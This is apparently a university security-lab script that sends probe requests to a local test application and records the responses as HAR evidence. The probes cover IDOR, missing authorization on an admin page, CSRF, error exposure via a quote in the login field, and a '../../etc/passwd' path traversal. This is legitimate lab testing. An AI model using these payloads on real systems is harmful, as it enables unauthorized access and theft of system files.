from __future__ import annotations

import datetime
import json
import os
import time
import urllib.parse
import requests

BASE = "http://127.0.0.1:8080"


def _to_har_entry(resp: requests.Response, label: str, elapsed_ms: float) -> dict:
    req = resp.request
    parsed = urllib.parse.urlparse(req.url)
    qs = [{"name": k, "value": v} for k, v in urllib.parse.parse_qsl(parsed.query)]
    req_headers = [{"name": k, "value": v} for k, v in req.headers.items()]
    resp_headers = [{"name": k, "value": v} for k, v in resp.headers.items()]
    body_text = req.body.decode("utf-8", errors="replace") if isinstance(req.body, bytes) else (req.body or "")
    entry = {
        "comment": label,
        "startedDateTime": datetime.datetime.now(datetime.timezone.utc).isoformat(),
        "time": round(elapsed_ms, 2),
        "request": {
            "method": req.method,
            "url": req.url,
            "httpVersion": "HTTP/1.1",
            "cookies": [],
            "headers": req_headers,
            "queryString": qs,
            "headersSize": -1,
            "bodySize": len(body_text.encode("utf-8")),
        },
        "response": {
            "status": resp.status_code,
            "statusText": resp.reason or "",
            "httpVersion": "HTTP/1.1",
            "cookies": [],
            "headers": resp_headers,
            "content": {
                "size": len(resp.content),
                "mimeType": resp.headers.get("Content-Type", "text/html"),
                "text": resp.text[:2000],
            },
            "redirectURL": resp.headers.get("Location", ""),
            "headersSize": -1,
            "bodySize": len(resp.content),
        },
        "cache": {},
        "timings": {"send": 0, "wait": round(elapsed_ms, 2), "receive": 0},
    }
    if body_text:
        entry["request"]["postData"] = {
            "mimeType": req.headers.get("Content-Type", "application/x-www-form-urlencoded"),
            "text": body_text,
        }
    return entry


def main() -> None:
    entries: list[dict] = []

    s = requests.Session()
    s.post(f"{BASE}/login", data={"login": "kovalenko", "password": "koval-2026"}, timeout=5)

    t0 = time.perf_counter()
    r_idor = s.get(f"{BASE}/document/8", timeout=5)
    entries.append(_to_har_entry(r_idor, "B5_IDOR_CWE-639", (time.perf_counter() - t0) * 1000))

    t0 = time.perf_counter()
    r_admin = requests.get(f"{BASE}/admin/users", timeout=5)
    entries.append(_to_har_entry(r_admin, "B10_MissingAuth_CWE-862", (time.perf_counter() - t0) * 1000))

    t0 = time.perf_counter()
    r_csrf = s.post(
        f"{BASE}/profile",
        data={"full_name": "Коваленко О. П. (CSRF-test)", "email": "csrf-test@stand.local"},
        allow_redirects=False,
        timeout=5,
    )
    entries.append(_to_har_entry(r_csrf, "B4_CSRF_CWE-352", (time.perf_counter() - t0) * 1000))
    s.post(f"{BASE}/profile", data={"full_name": "Коваленко О. П.", "email": "kovalenko@stand.local"}, timeout=5)

    t0 = time.perf_counter()
    r_err = requests.post(f"{BASE}/login", data={"login": "'", "password": "x"}, timeout=5)
    entries.append(_to_har_entry(r_err, "B9_ErrorExposure_CWE-209", (time.perf_counter() - t0) * 1000))

    t0 = time.perf_counter()
    r_trav = requests.get(f"{BASE}/download", params={"name": "../../etc/passwd"}, timeout=5)
    entries.append(_to_har_entry(r_trav, "B7_PathTraversal_CWE-22", (time.perf_counter() - t0) * 1000))

    har = {
        "log": {
            "version": "1.2",
            "creator": {"name": "bpz-lab5-har-recorder", "version": "1.0"},
            "entries": entries,
        }
    }
    out_path = os.path.join(os.path.dirname(__file__), "evidence_variant18.har")
    with open(out_path, "w", encoding="utf-8") as fh:
        json.dump(har, fh, ensure_ascii=False, indent=2)
    print(f"Збережено HAR ({len(entries)} записів): {out_path}")
    for e in entries:
        print(f"  {e['comment']}: {e['request']['method']} {e['request']['url']} -> HTTP {e['response']['status']} ({e['response']['content']['size']} B)")


if __name__ == "__main__":
    main()
